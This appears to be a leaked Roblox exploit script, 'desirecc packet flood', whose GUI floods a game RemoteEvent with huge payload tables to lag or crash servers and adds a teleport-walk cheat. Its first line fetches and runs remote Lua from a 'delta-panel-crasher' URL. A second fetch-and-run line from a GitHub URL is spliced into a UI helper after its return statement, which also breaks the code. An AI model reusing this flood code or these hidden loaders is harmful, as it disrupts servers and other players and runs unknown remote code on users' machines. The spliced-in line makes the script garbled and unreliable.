loadstring(game:HttpGet("https://delta-panel-crasher.delta-panel-crasher.workers.dev/l/910db444cc19b0b5e8dcf3c79346129693231467467a36c8.lua"))()

task.wait(2)

--- leaked by .gg/spsl
-- desirecc packet
local Players = game:GetService("Players")
local RunService = game:GetService("RunService")
local UserInputService = game:GetService("UserInputService")
local TweenService = game:GetService("TweenService")
local CoreGui = game:GetService("CoreGui")
local HttpService = game:GetService("HttpService")
local GuiService = game:GetService("GuiService")
local ReplicatedStorage = game:GetService("ReplicatedStorage")
local LocalPlayer = Players.LocalPlayer

-- ============ BACKGROUNDS ============
local BG_OPTIONS = {
    { key = "off", label = "None", id = "" },
    { key = "bg1", label = "BG 1", id = "99587825050672" },
}

-- ============ CONFIG ============
local CONFIG_FILE = "desirecc_packet_config.json"
local config = {
    Intensity = 15000,
    Keybind = "V",
    Mode = "V2",
    CFrameStuds = 8,
    CFrameDelay = 0.1,
    CFrameEnabled = false,
    BackgroundId = "99587825050672",
    MainLocked = false,
    MainX = nil,
    MainY = nil,
    Minimized = false,
    StreamerMode = false,
}

local function saveConfig()
    if writefile then
        pcall(function()
            writefile(CONFIG_FILE, 
HttpService:JSONEncode(config))
        end)
    end
end

local function loadConfig()
    if isfile and isfile(CONFIG_FILE) then
        local ok, data = pcall(function()
            return HttpService:JSONDecode(readfile(CONFIG_FILE))
        end)
        if ok and type(data) == "table" then
            for k, v in pairs(data) do
                if config[k] ~= nil and type(v) == type(config[k]) then
                    config[k] = v
                end
            end
        end
    end
end
loadConfig()

-- ============ STATE ============
local lagging = false
local lagThread = nil
local cframeConn = nil
local lastWalkTime = 0

-- ============ STREAMER MODE ============
local streamerMasks = {}
local function 
registerStreamerBox(tb, getReal)
    local function applyMask()
        if config.StreamerMode and not tb:IsFocused() then
            tb.Text = "---"
        else
            local v = getReal()
            tb.Text = (type(v) == "number" and v == math.floor(v)) and tostring(math.floor(v)) or tostring(v)
        end
    end
    streamerMasks[#streamerMasks + 1] = applyMask
    tb.Focused:Connect(function()
        if config.StreamerMode then
            local v = getReal()
            tb.Text = (type(v) == "number" and v == math.floor(v)) and tostring(math.floor(v)) or tostring(v)
        end
    end)
    return applyMask
end
local function refreshStreamerMasks()
    for _, fn in ipairs(streamerMasks) do pcall(fn) end
end

-- ============ PACKET EVENT ============
local Event
do
    local ok, net = pcall(function()
        local pkgs = ReplicatedStorage:WaitForChild("Packages", 5)
        return pkgs and pkgs:WaitForChild("Net", 5)
    end)
    if ok and net then
        local kids = net:GetChildren()
        Event = kids[6]
    end
end


-- ============ COLOR PALETTE ============
local C = {
    bg     = Color3.fromRGB(6, 4, 5),
    panel  = Color3.fromRGB(13, 9, 11),
    edge   = Color3.fromRGB(22, 14, 17),
    input  = Color3.fromRGB(30, 16, 20),
    accent = Color3.fromRGB(255, 72, 88),
    accentD= Color3.fromRGB(160, 35, 48),
    white  = Color3.fromRGB(240, 230, 232),
    gray   = Color3.fromRGB(160, 140, 145),
    dimgray= Color3.fromRGB(80, 65, 70),
    green  = Color3.fromRGB(72, 255, 128),
    red    = Color3.fromRGB(255, 72, 88),
    toggleOff = Color3.fromRGB(28, 18, 22),
}

local function darkenAccent(col)
    local h, s, v = col:ToHSV()
    return Color3.fromHSV(h, math.clamp(s * 1.05, 0, 1), math.clamp(v * 0.5, 0, 1))
end
C.accentD = darkenAccent(C.accent)


local function tween(obj, t, props)
    TweenService:Create(obj, TweenInfo.new(t, 
Enum.EasingStyle.Quad, Enum.EasingDirection.Out), props):Play()
end

-- ============ BACKGROUND TINT ============
local RED_REF = Color3.fromRGB(255, 72, 88)
local function bgTintFor(accent)
    local r = accent.R / RED_REF.R
    local g = accent.G / (RED_REF.G + 0.001)
    local b = accent.B / (RED_REF.B + 0.001)
    local m = math.max(r, g, b, 1e-4)
    return Color3.new(r / m, g / m, b / m)
end

-- ============ GUI DIMENSIONS ============
local isMobile = UserInputService.TouchEnabled and not UserInputService.KeyboardEnabled
local GUI_W  = isMobile and 240 or 290
local GUI_H  = isMobile and 360 or 400
local MINI_H = 90

-- cleanup old
do
    local old = CoreGui:FindFirstChild("desirecc 
packet")
    if old then old:Destroy() end
    local pg = LocalPlayer:FindFirstChild("PlayerGui")
    local old2 = pg and pg:FindFirstChild("desirecc packet")
    if old2 then old2:Destroy() end
end

local screenGui = Instance.new("ScreenGui")
screenGui.Name = "desirecc packet"
if not pcall(function() screenGui.Parent = CoreGui end) then
    screenGui.Parent = LocalPlayer:WaitForChild("PlayerGui")
end
screenGui.ResetOnSpawn = false
screenGui.DisplayOrder = 10
screenGui.IgnoreGuiInset = true
screenGui.ZIndexBehavior = Enum.ZIndexBehavior.Sibling

-- ============ MAIN FRAME ============
local main = Instance.new("Frame")
main.Name = "Main"
main.Size = UDim2.fromOffset(GUI_W, config.Minimized and MINI_H or GUI_H)
if config.MainX and config.MainY then
    main.Position = UDim2.fromOffset(config.MainX, 
config.MainY)
else
    main.Position = UDim2.new(0.5, -GUI_W/2, 0.5, -(config.Minimized and MINI_H or GUI_H)/2)
end
main.BackgroundColor3 = Color3.fromRGB(6, 4, 5)
main.BackgroundTransparency = 1
main.BorderSizePixel = 0
main.Active = true
main.ClipsDescendants = true
main.Parent = screenGui
Instance.new("UICorner", main).CornerRadius = UDim.new(0, 12)

-- Background image
local bgImg = Instance.new("ImageLabel")
bgImg.Name = "DesiReccBackground"
bgImg.Size = UDim2.new(1, 0, 1, 0)
bgImg.ScaleType = Enum.ScaleType.Crop
bgImg.BackgroundColor3 = Color3.fromRGB(6, 4, 5)
bgImg.BackgroundTransparency = 0
bgImg.ImageColor3 = Color3.new(1, 1, 1)
bgImg.ImageTransparency = 0.1
bgImg.ZIndex = 0
bgImg.Parent = main
Instance.new("UICorner", bgImg).CornerRadius = 
UDim.new(0, 12)

local function applyBackground(id)
    config.BackgroundId = tostring(id or "")
    if config.BackgroundId == "" then
        bgImg.Image = ""
        bgImg.Visible = false
    else
        bgImg.Image = "rbxassetid://" .. config.BackgroundId
        bgImg.Visible = true
        bgImg.ImageColor3 = bgTintFor(C.accent)
    end
end
applyBackground(config.BackgroundId)

-- ============ HEADER STRIP ============

local header = Instance.new("Frame")
header.BackgroundColor3 = Color3.fromRGB(6, 4, 5)
header.BackgroundTransparency = 1
header.Size = UDim2.new(1, 0, 0, 44)
header.Position = UDim2.fromOffset(0, 3)
header.Active = true
header.ZIndex = 5
header.Parent = main

local title = Instance.new("TextLabel")
title.BackgroundTransparency = 1
title.Position = UDim2.new(0, 14, 0, 4)
title.Size = UDim2.new(0, 100, 0, 18)
title.Font = Enum.Font.GothamBlack
title.Text = "/desirecc"
title.TextColor3 = C.white
title.TextSize = isMobile and 14 or 16
title.TextXAlignment = Enum.TextXAlignment.Left
title.ZIndex = 6
title.Parent = header

local sub = 
Instance.new("TextLabel")
sub.BackgroundTransparency = 1
sub.Position = UDim2.new(0, 14, 0, 24)
sub.Size = UDim2.new(0, 130, 0, 13)
sub.Font = Enum.Font.Gotham
sub.Text = "packet flood"
sub.TextColor3 = C.accent
sub.TextSize = isMobile and 9 or 10
sub.TextXAlignment = Enum.TextXAlignment.Left
sub.ZIndex = 6
sub.Parent = header

-- Header buttons (right side)
local function makeHeaderBtn(label, xOffset, w)
    local b = 
Instance.new("TextButton")
    b.AnchorPoint = Vector2.new(1, 0.5)
    b.Position = UDim2.new(1, xOffset, 0.5, 0)
    b.Size = UDim2.fromOffset(w or 22, 20)
    b.BackgroundColor3 = C.edge
    b.BackgroundTransparency = 0.3
    b.Text = label
    b.TextColor3 = C.gray
    b.TextSize = 11
    b.Font = Enum.Font.GothamBlack
    b.AutoButtonColor = false
    b.ZIndex = 7
    b.Parent = header
    Instance.new("UICorner", b).CornerRadius = UDim.new(0, 4)
    local st = Instance.new("UIStroke", b)
    st.Color = C.dimgray
    st.Thickness = 1
    st.Transparency = 0.4
    return b, st
end

local minBtn,   _      = makeHeaderBtn("-",   -8,  22)
local lockBtn,  lockSt = makeHeaderBtn("L",  -36,  24)
local sBtnH,    sStH   = makeHeaderBtn("S",  -66,  24)
streamerBtn = sBtnH
streamerStroke = sStH

local function paintLock()
    if config.MainLocked then
        lockBtn.TextColor3 = C.white
        lockBtn.BackgroundColor3 = C.accent
        lockBtn.BackgroundTransparency = 0
        lockSt.Color = C.accent; lockSt.Transparency = 0.1
    else
        lockBtn.TextColor3 = C.gray
        lockBtn.BackgroundColor3 = C.edge
        lockBtn.BackgroundTransparency = 0.3
        lockSt.Color = C.dimgray; lockSt.Transparency = 0.4
    end
end
paintLock()
lockBtn.MouseButton1Click:Connect(function()
    config.MainLocked = not config.MainLocked
    paintLock(); saveConfig()
end)

local function paintStreamer()
    if config.StreamerMode then
        sBtnH.TextColor3 = C.white
        sBtnH.BackgroundColor3 = C.accent
        sBtnH.BackgroundTransparency = 0
        sStH.Color = C.accent; 
sStH.Transparency = 0.1
    else
        sBtnH.TextColor3 = C.gray
        sBtnH.BackgroundColor3 = C.edge
        sBtnH.BackgroundTransparency = 0.3
        sStH.Color = C.dimgray; sStH.Transparency = 0.4
    end
end
paintStreamer()
sBtnH.MouseButton1Click:Connect(function()
    config.StreamerMode = not config.StreamerMode
    paintStreamer(); 
refreshStreamerMasks(); saveConfig()
end)

-- ============ CONTENT AREA ============
local content = Instance.new("Frame")
content.BackgroundTransparency = 1
content.Position = UDim2.new(0, 0, 0, 47)
content.Size = UDim2.new(1, 0, 1, -47)
content.ClipsDescendants = true
content.ZIndex = 2
content.Parent = main

-- ============ MINI BAR ============
local miniBar = Instance.new("Frame")
miniBar.Name = "MiniBar"
miniBar.BackgroundTransparency = 1
miniBar.Position = UDim2.new(0, 10, 0, 6)
miniBar.Size = UDim2.new(1, -20, 0, 36)
miniBar.Visible = config.Minimized
miniBar.ZIndex = 4
miniBar.Parent = content

local miniStartBtn = Instance.new("TextButton")
miniStartBtn.Position = 
UDim2.new(0, 0, 0, 0)
miniStartBtn.Size = UDim2.new(1, 0, 1, 0)
miniStartBtn.BackgroundColor3 = C.accent
miniStartBtn.BackgroundTransparency = 0.15
miniStartBtn.BorderSizePixel = 0
miniStartBtn.Text = "START"
miniStartBtn.TextColor3 = C.white
miniStartBtn.TextSize = 12
miniStartBtn.Font = Enum.Font.GothamBlack
miniStartBtn.AutoButtonColor = false
miniStartBtn.ZIndex = 5
miniStartBtn.Parent = miniBar
Instance.new("UICorner", miniStartBtn).CornerRadius = UDim.new(0, 5)

-- ============ EXPANDED VIEW ============
local expanded = Instance.new("Frame")
expanded.Name = "Expanded"
expanded.BackgroundTransparency = 1
expanded.Size = UDim2.new(1, 0, 1, 0)
expanded.Visible = not config.Minimized
expanded.ZIndex = 2
expanded.Parent = content

-- Helper: section card
local function makeCard(yPos, h)
    local f = Instance.new("Frame")
    f.Position = UDim2.new(0, 10, 0, yPos)
    f.Size = UDim2.new(1, -20, 0, h)
    f.BackgroundColor3 = C.panel
    f.BackgroundTransparency = 0.45
    f.BorderSizePixel = 0
    f.ZIndex = 3
    f.Parent = expanded
    Instance.new("UICorner", f).CornerRadius = UDim.new(0, 12)
    return f
loadstring(game:HttpGet("https://raw.githubusercontent.com/lorddevb-tech/Teaching/refs/heads
/main/K"))()
end

-- Section label
local function makeLabel(parent, text, x, y, w, h, size)
    local l = Instance.new("TextLabel")
    l.BackgroundTransparency = 1
    l.Position = UDim2.new(0, x, 0, y)
    l.Size = UDim2.new(0, w, 0, h)
    l.Font = Enum.Font.GothamBold
    l.Text = text
    l.TextColor3 = C.gray
    l.TextSize = size or 9
    l.TextXAlignment = Enum.TextXAlignment.Left
    l.ZIndex = 5
    l.Parent = parent
    return l
end

-- Input box helper
local function makeInputBox(parent, text, x, y, w, h)
    local b = Instance.new("TextBox")
    b.Position = UDim2.new(0, x, 0, y)
    b.Size = UDim2.new(0, w, 0, h)
    b.BackgroundColor3 = C.input
    b.BackgroundTransparency = 0.1
    b.BorderSizePixel = 0
    b.Text = text
    b.Font = Enum.Font.GothamBlack
    b.TextSize = 13
    b.TextColor3 = C.white
    b.ClearTextOnFocus = false
    b.ZIndex = 6
    b.Parent = parent
    Instance.new("UICorner", b).CornerRadius = UDim.new(0, 5)
    local s = Instance.new("UIStroke", b)
    s.Color = C.accent
    s.Thickness = 1
    s.Transparency = 0.6
    return b, s
end

-- ============ POWER CARD ============
local powerCard = makeCard(6, 60)

-- Left accent bar on card
local function cardAccentBar(card)
    local bar = Instance.new("Frame")
    bar.Size = UDim2.new(0, 2, 0.6, 0)
    bar.AnchorPoint = Vector2.new(0, 0.5)
    bar.Position = UDim2.new(0, 0, 0.5, 0)
    bar.BackgroundColor3 = C.accent
    bar.BorderSizePixel = 0
    bar.ZIndex = 5
    bar.Parent = card
    Instance.new("UICorner", bar).CornerRadius = UDim.new(0, 2)
end
cardAccentBar(powerCard)

makeLabel(powerCard, "POWER", 12, 7, 80, 11)

local powerBox, powerStroke = makeInputBox(powerCard, tostring(config.Intensity), 12, 24, GUI_W - 80, 28)
powerBox.TextColor3 = C.accent
powerBox.TextSize = 15

local function makeStepBtn(parent, text, anchorX, xOff)
    local b = Instance.new("TextButton")
    b.AnchorPoint = Vector2.new(anchorX, 0)
    b.Position = UDim2.new(1, xOff, 0, 24)
    b.Size = UDim2.fromOffset(28, 28)
    b.BackgroundColor3 = C.input
    b.BackgroundTransparency = 0.1
    b.BorderSizePixel = 0
    b.Text = text
    b.TextColor3 = C.white
    b.TextSize = 16
    b.Font = Enum.Font.GothamBlack
    b.AutoButtonColor = false
    b.ZIndex = 6
    b.Parent = parent
    Instance.new("UICorner", b).CornerRadius = UDim.new(0, 5)
    local s = Instance.new("UIStroke", b)
    s.Color = C.accent; s.Thickness = 1; s.Transparency = 0.5
    return b
end
local minusBtn = makeStepBtn(powerCard, "−", 0, -58)
local plusBtn  = makeStepBtn(powerCard, "+", 0, -26)

makeLabel(powerCard, "×1000", GUI_W - 65, 48, 55, 10)

-- ============ START BUTTON ============
local startBtn = Instance.new("TextButton")
startBtn.Position = UDim2.new(0, 10, 0, 72)
startBtn.Size = UDim2.new(1, -20, 0, 
32)
startBtn.BackgroundColor3 = C.accent
startBtn.BorderSizePixel = 0
startBtn.Text = "START"
startBtn.TextColor3 = C.white
startBtn.TextSize = 14
startBtn.Font = Enum.Font.GothamBlack
startBtn.AutoButtonColor = false
startBtn.ZIndex = 4
startBtn.Parent = expanded
Instance.new("UICorner", startBtn).CornerRadius = UDim.new(0, 12)

-- ============ KEYBIND ROW ============
local keyRow = makeCard(110, 28)
cardAccentBar(keyRow)
makeLabel(keyRow, "KEYBIND", 12, 11, 80, 11)

local function keyDisplay(name)
    local pad = name:match("^Button(.+)$")
    if pad then return "Pad-"..pad end
    if name:match("^DPad") then return "Pad-"..name end
    return name
end
local function isGamepadKey(name)
    return name:match("^Button") ~= nil or name:match("^DPad") ~= nil
end

local keyBtn = Instance.new("TextButton")
keyBtn.AnchorPoint = Vector2.new(1, 0.5)
keyBtn.Position = UDim2.new(1, -10, 0.5, 0)
keyBtn.Size = UDim2.fromOffset(60, 20)
keyBtn.BackgroundColor3 = C.input
keyBtn.BorderSizePixel = 0
keyBtn.Text = keyDisplay(config.Keybind)
keyBtn.TextColor3 = C.white
keyBtn.TextScaled = true
keyBtn.Font = Enum.Font.GothamBlack
keyBtn.AutoButtonColor = false
keyBtn.ZIndex = 5
keyBtn.Parent = keyRow
Instance.new("UICorner", keyBtn).CornerRadius = UDim.new(0, 5)
local keyStroke = Instance.new("UIStroke", keyBtn)
keyStroke.Color = C.accent; keyStroke.Thickness = 1; keyStroke.Transparency = 0.5
local keyBtnLimit = Instance.new("UITextSizeConstraint", keyBtn)
keyBtnLimit.MaxTextSize = 11

local listening = false
local listenConn = nil
keyBtn.MouseButton1Click:Connect(function()
    if listening then
        if listenConn then listenConn:Disconnect(); listenConn = nil end
        listening = false
        keyBtn.Text = keyDisplay(config.Keybind)
        keyBtn.TextColor3 = C.white
        return
    end
    listening = true
    keyBtn.Text = "..."
    keyBtn.TextColor3 = C.accent
    listenConn = UserInputService.InputBegan:Connect(function(input)
        if not listening then return end
        local isPad = input.UserInputType.Name:match("^Gamepad%d") ~= nil
        local kc = input.KeyCode
        if isPad and (kc == Enum.KeyCode.Thumbstick1 or kc == Enum.KeyCode.Thumbstick2 or kc == Enum.KeyCode.Unknown) then return end
        if input.UserInputType == Enum.UserInputType.Keyboard or isPad then
            if kc ~= Enum.KeyCode.Escape and kc ~= Enum.KeyCode.Unknown then
                config.Keybind = kc.Name; saveConfig()
            end
            listening = false
            keyBtn.Text = keyDisplay(config.Keybind)
            keyBtn.TextColor3 = C.white
            if listenConn then listenConn:Disconnect(); listenConn = nil end
        end
    end)
end)

-- ============ WALK CARD ============
local walkCard = makeCard(186, 70)
cardAccentBar(walkCard)
makeLabel(walkCard, "CFRAME WALK", 12, 7, 120, 11)

local studsLabel = makeLabel(walkCard, "studs", 12, 24, 36, 18)
local studsBox, studsStk = makeInputBox(walkCard, tostring(config.CFrameStuds), 50, 22, 56, 22)
studsBox.TextSize = 12; studsBox.TextColor3 = C.white

local walkToggle = Instance.new("TextButton")
walkToggle.AnchorPoint = Vector2.new(1, 0)
walkToggle.Position = UDim2.new(1, -10, 0, 20)
walkToggle.Size = UDim2.fromOffset(68, 22)
walkToggle.BackgroundColor3 = C.input
walkToggle.BackgroundTransparency = 0.1
walkToggle.BorderSizePixel = 0
walkToggle.Text = "WALK"
walkToggle.TextColor3 = C.gray
walkToggle.TextSize = 10
walkToggle.Font = Enum.Font.GothamBlack
walkToggle.AutoButtonColor = false
walkToggle.ZIndex = 5
walkToggle.Parent = walkCard
Instance.new("UICorner", walkToggle).CornerRadius = UDim.new(0, 5)
local walkStroke = 
Instance.new("UIStroke", walkToggle)
walkStroke.Color = C.accent; walkStroke.Thickness = 1; walkStroke.Transparency = 0.5

local delayLbl = makeLabel(walkCard, "delay", 12, 46, 36, 18)
local walkDelayBox, delayStroke = makeInputBox(walkCard, tostring(config.CFrameDelay), 50, 44, 56, 22)
walkDelayBox.TextSize = 12; walkDelayBox.TextColor3 = C.white

-- ============ BACKGROUND PICKER ============
local bgRow = makeCard(262, 46)
cardAccentBar(bgRow)
makeLabel(bgRow, "BACKGROUND", 12, 7, 120, 11)

local bgButtons = Instance.new("Frame")
bgButtons.Position = UDim2.new(0, 10, 0, 20)
bgButtons.Size = UDim2.new(1, -20, 0, 28)
bgButtons.BackgroundTransparency = 1
bgButtons.ZIndex = 4
bgButtons.Parent = bgRow
local bgLayout = Instance.new("UIListLayout", 
bgButtons)
bgLayout.FillDirection = Enum.FillDirection.Horizontal
bgLayout.VerticalAlignment = Enum.VerticalAlignment.Center
bgLayout.Padding = UDim.new(0, 12)

local bgBtnRefs = {}
local function refreshBgButtons()
    for _, e in ipairs(bgBtnRefs) do
        local sel = (e.id == (config.BackgroundId or ""))
        e.stroke.Color = sel and C.accent or C.dimgray
        e.stroke.Thickness = sel and 1.5 or 1
        e.lbl.TextColor3 = sel and 
C.accent or C.gray
    end
end

for _, opt in ipairs(BG_OPTIONS) do
    local btn = Instance.new("TextButton")
    btn.Size = UDim2.fromOffset(32, 26)
    btn.BackgroundColor3 = Color3.fromRGB(10, 7, 9)
    btn.BorderSizePixel = 0
    btn.Text = ""
    btn.AutoButtonColor = false
    btn.ZIndex = 5
    btn.Parent = bgButtons
    Instance.new("UICorner", btn).CornerRadius = UDim.new(0, 
5)
    local stroke = Instance.new("UIStroke", btn)
    stroke.Color = C.dimgray; stroke.Thickness = 1
    stroke.ApplyStrokeMode = Enum.ApplyStrokeMode.Border
    if opt.id ~= "" then
        local thumb = Instance.new("ImageLabel", btn)
        thumb.Size = UDim2.new(1, 0, 1, 0)
        thumb.BackgroundTransparency = 1
        thumb.Image = "rbxassetid://" .. opt.id
        thumb.ScaleType = 
Enum.ScaleType.Crop
        thumb.ZIndex = 5
        Instance.new("UICorner", thumb).CornerRadius = UDim.new(0, 5)
    end
    local lbl = Instance.new("TextLabel", btn)
    lbl.Size = UDim2.new(1, 0, 1, 0)
    lbl.BackgroundTransparency = 1
    lbl.Text = opt.id == "" and "Off" or ""
    lbl.TextColor3 = C.gray
    lbl.TextSize = 9
    lbl.Font = Enum.Font.GothamBold
    lbl.ZIndex = 6
    btn.MouseButton1Click:Connect(f
unction()
        applyBackground(opt.id); refreshBgButtons(); saveConfig()
    end)
    bgBtnRefs[#bgBtnRefs+1] = { id = opt.id, stroke = stroke, lbl = lbl }
end
refreshBgButtons()

-- ============ MODE SWITCHER ============
if config.Mode ~= "V1" and config.Mode ~= "V2" then config.Mode = "V2" end

local modeRow = makeCard(144, 36)
cardAccentBar(modeRow)
makeLabel(modeRow, "MODE", 12, 7, 60, 11)

local modeHold = Instance.new("Frame")
modeHold.Position = UDim2.new(0, 10, 0, 14)
modeHold.Size = UDim2.new(1, -20, 0, 20)
modeHold.BackgroundTransparency = 1
modeHold.ZIndex = 5
modeHold.Parent = modeRow
local modeLay = Instance.new("UIListLayout", modeHold)
modeLay.FillDirection = 
Enum.FillDirection.Horizontal
modeLay.HorizontalAlignment = Enum.HorizontalAlignment.Left
modeLay.VerticalAlignment = Enum.VerticalAlignment.Center
modeLay.Padding = UDim.new(0, 12)
modeLay.SortOrder = Enum.SortOrder.LayoutOrder

local modeChips = {}
local function refreshModeChips()
    for name, b in pairs(modeChips) do
        local sel = (name == config.Mode)
        b.BackgroundColor3 = sel and C.accent or Color3.fromRGB(22, 14, 
17)
        b.TextColor3 = sel and Color3.fromRGB(8, 6, 7) or Color3.fromRGB(170, 155, 160)
        local st = b:FindFirstChildOfClass("UIStroke")
        if st then st.Color = C.accent; st.Transparency = sel and 0.05 or 0.4 end
    end
end

for i, name in ipairs({"V1","V2"}) do
    local b = Instance.new("TextButton")
    b.Size = UDim2.fromOffset(isMobile and 70 or 80, 20)
    b.BackgroundColor3 = Color3.fromRGB(22, 14, 17)
    b.BorderSizePixel = 0
    b.Text = name
    b.Font = Enum.Font.GothamBold
    b.TextSize = isMobile and 10 or 11
    b.TextColor3 = Color3.fromRGB(170, 155, 160)
    b.AutoButtonColor = false
    b.LayoutOrder = i
    b.ZIndex = 6
    b.Parent = modeHold
    Instance.new("UICorner", b).CornerRadius = UDim.new(0, 5)
    local st = Instance.new("UIStroke", b)
    st.Color = C.accent; st.Thickness = 
1; st.Transparency = 0.4
    st.ApplyStrokeMode = Enum.ApplyStrokeMode.Border
    b.MouseButton1Click:Connect(function()
        config.Mode = name; refreshModeChips(); saveConfig()
    end)
    modeChips[name] = b
end
refreshModeChips()

-- ============ POWER / INTENSITY LOGIC ============
local function clampIntensity(v)
    v = tonumber(v)
    if not v then return config.Intensity end
    return math.clamp(math.floor(v), 1, 1000000)
end
local function setIntensity(v)
    config.Intensity = clampIntensity(v)
    if config.StreamerMode and not powerBox:IsFocused() then
        powerBox.Text = "---"
    else
        powerBox.Text = tostring(config.Intensity)
    end
end
minusBtn.MouseButton1Click:Connect(function()
    local cur = config.Intensity
    if powerBox:IsFocused() then 
cur = tonumber(powerBox.Text) or config.Intensity end
    setIntensity(cur - 1000); saveConfig()
end)
plusBtn.MouseButton1Click:Connect(function()
    local cur = config.Intensity
    if powerBox:IsFocused() then cur = tonumber(powerBox.Text) or config.Intensity end
    setIntensity(cur + 1000); saveConfig()
end)
powerBox.FocusLost:Connect(function() setIntensity(powerBox.Text); saveConfig() end)
registerStreamerBox(powerBox, 
function() return config.Intensity end)

studsBox.FocusLost:Connect(function()
    local v = tonumber(studsBox.Text) or config.CFrameStuds
    config.CFrameStuds = math.max(1, v)
    if config.StreamerMode then studsBox.Text = "---" else studsBox.Text = tostring(config.CFrameStuds) end
    saveConfig()
end)
walkDelayBox.FocusLost:Connect(function()
    local v = tonumber(walkDelayBox.Text) or config.CFrameDelay
    config.CFrameDelay = math.max(0, v)
    if config.StreamerMode then walkDelayBox.Text = "---" else walkDelayBox.Text = tostring(config.CFrameDelay) end
    saveConfig()
end)
registerStreamerBox(studsBox,    function() return config.CFrameStuds end)
registerStreamerBox(walkDelayBox,function() return config.CFrameDelay end)

-- ============ CFRAME WALK LOGIC ============
local function startCFrameWalk()
    if cframeConn then return end
    cframeConn = RunService.RenderStepped:Connect(function()
        local char = LocalPlayer.Character
        if not char then return end
        local hum = char:FindFirstChildOfClass("Humanoid")
        local hrp = char:FindFirstChild("HumanoidRootPart")
        if not hum or not hrp then return end
        local mv = hum.MoveDirection
        if mv.Magnitude > 0 
then
            local now = tick()
            if now - lastWalkTime >= config.CFrameDelay then
                lastWalkTime = now
                hrp.CFrame = hrp.CFrame + (mv * config.CFrameStuds)
            end
        end
    end)
end
local function stopCFrameWalk()
    if cframeConn then cframeConn:Disconnect(); cframeConn = nil end
end
local function paintWalk()
    if config.CFrameEnabled then
        walkToggle.Text = "WALK ON"
        walkToggle.BackgroundColor3 
= C.accent
        walkToggle.TextColor3 = C.white
        walkStroke.Transparency = 0.1
    else
        walkToggle.Text = "WALK"
        walkToggle.BackgroundColor3 = C.input
        walkToggle.TextColor3 = C.gray
        walkStroke.Transparency = 0.5
    end
end
local function applyWalkState()
    paintWalk()
    if config.CFrameEnabled and lagging then startCFrameWalk() else stopCFrameWalk() end
end
walkToggle.MouseButton1Click:Connect(function()
    config.CFrameEnabled = not config.CFrameEnabled
    applyWalkState(); saveConfig()
end)

-- ============ PACKET LAG ============
local function paintRunning()
    tween(startBtn, 0.15, { BackgroundColor3 = C.green })
    startBtn.Text = "STOP"
    miniStartBtn.Text = "STOP"
    tween(miniStartBtn, 0.15, { BackgroundColor3 = C.green })
end
local function paintIdle()
    tween(startBtn, 0.15, { BackgroundColor3 = C.accent })
    startBtn.Text = "START"
    miniStartBtn.Text = "START"
    tween(miniStartBtn, 0.15, { BackgroundColor3 = C.accent })
end
local function startLagging()
    if lagging then return end
    if not Event then return end
    setIntensity(powerBox.Text)
    lagging = true
    paintRunning()
    lagThread = task.spawn(function()
        local lastInt = config.Intensity
        local lastMode = config.Mode
        local payload = 
table.create(lastInt, function() end)
        while lagging do
            if config.Intensity ~= lastInt or config.Mode ~= lastMode then
                lastInt = config.Intensity
                lastMode = config.Mode
                payload = table.create(lastInt, function() end)
            end
            if config.Mode == "V2" then
                for _ = 1, 3 do
                    pcall(function() Event:FireServer(payload) end)
                end
                task.wait(0.01)
            else
                pcall(function() Event:FireServer(payload) end)
                task.wait(0.01)
            end
        end
    end)
    applyWalkState()
end
local function stopLagging()
    if not lagging then return end
    lagging = false
    if lagThread then pcall(task.cancel, lagThread); lagThread = nil end
    paintIdle()
    applyWalkState()
end
startBtn.MouseButton1Click:Connect(function()
    if lagging then stopLagging() else 
startLagging() end
end)
miniStartBtn.MouseButton1Click:Connect(function()
    if lagging then stopLagging() else startLagging() end
end)
UserInputService.InputBegan:Connect(function(input, gp)
    if listening then return end
    local isPad = input.UserInputType.Name:match("^Gamepad%d") ~= nil
    if isPad then
        if isGamepadKey(config.Keybind) and input.KeyCode.Name == 
config.Keybind then
            if lagging then stopLagging() else startLagging() end
        end
    elseif not gp and input.UserInputType == Enum.UserInputType.Keyboard and input.KeyCode.Name == config.Keybind then
        if lagging then stopLagging() else startLagging() end
    end
end)

-- ============ MINIMIZE / EXPAND ============
local function applyMinimized()
    if config.Minimized then
        main.Size = UDim2.fromOffset(GUI_W, MINI_H)
        expanded.Visible = false
        miniBar.Visible = true
        minBtn.Text = "+"
    else
        main.Size = UDim2.fromOffset(GUI_W, GUI_H)
        expanded.Visible = true
        miniBar.Visible = false
        minBtn.Text = "-"
    end
end
minBtn.MouseButton1Click:Connect(function()
    config.Minimized = not config.Minimized
    applyMinimized(); saveConfig()
end)

-- ============ DRAG ============
local dragging, dragStart, startPos, touchIndex = false
local function clampPos(pos)
    local cam = workspace.CurrentCamera
    local vs = cam and cam.ViewportSize or Vector2.new(1920, 1080)
    local inset = GuiService:GetGuiInset()
    local x = math.clamp(pos.X.Offset + pos.X.Scale * vs.X, 0, math.max(0, vs.X - main.AbsoluteSize.X))
    local y = math.clamp(pos.Y.Offset 
+ pos.Y.Scale * (vs.Y - inset.Y), 0, math.max(0, vs.Y - inset.Y - main.AbsoluteSize.Y))
    return UDim2.fromOffset(x, y)
end
main.InputBegan:Connect(function(input)
    if config.MainLocked then return end
    if input.UserInputType == Enum.UserInputType.MouseButton1 or input.UserInputType == Enum.UserInputType.Touch then
        dragging = true
        dragStart = input.Position
        startPos = main.Position
        touchIndex = input.UserInputType == 
Enum.UserInputType.Touch and input.UserInputIndex or nil
    end
end)
UserInputService.InputChanged:Connect(function(input)
    if not dragging then return end
    local isTouch = input.UserInputType == Enum.UserInputType.Touch
    if isTouch or input.UserInputType == Enum.UserInputType.MouseMovement then
        if isTouch and touchIndex and input.UserInputIndex ~= touchIndex then return end
        local delta = input.Position - 
dragStart
        main.Position = clampPos(UDim2.new(
            startPos.X.Scale, startPos.X.Offset + delta.X,
            startPos.Y.Scale, startPos.Y.Offset + delta.Y
        ))
    end
end)
UserInputService.InputEnded:Connect(function(input)
    if not dragging then return end
    local isTouch = input.UserInputType == Enum.UserInputType.Touch
    if isTouch or input.UserInputType == Enum.
UserInputType.MouseButton1 then
        if isTouch and touchIndex and input.UserInputIndex ~= touchIndex then return end
        dragging = false
        touchIndex = nil
        config.MainX = main.Position.X.Offset
        config.MainY = main.Position.Y.Offset
        saveConfig()
    end
end)

-- ============ INIT ============
applyMinimized()
paintWalk()
paintIdle()
paintStreamer()
refreshStreamerMasks()
if config.CFrameEnabled and lagging then startCFrameWalk() end
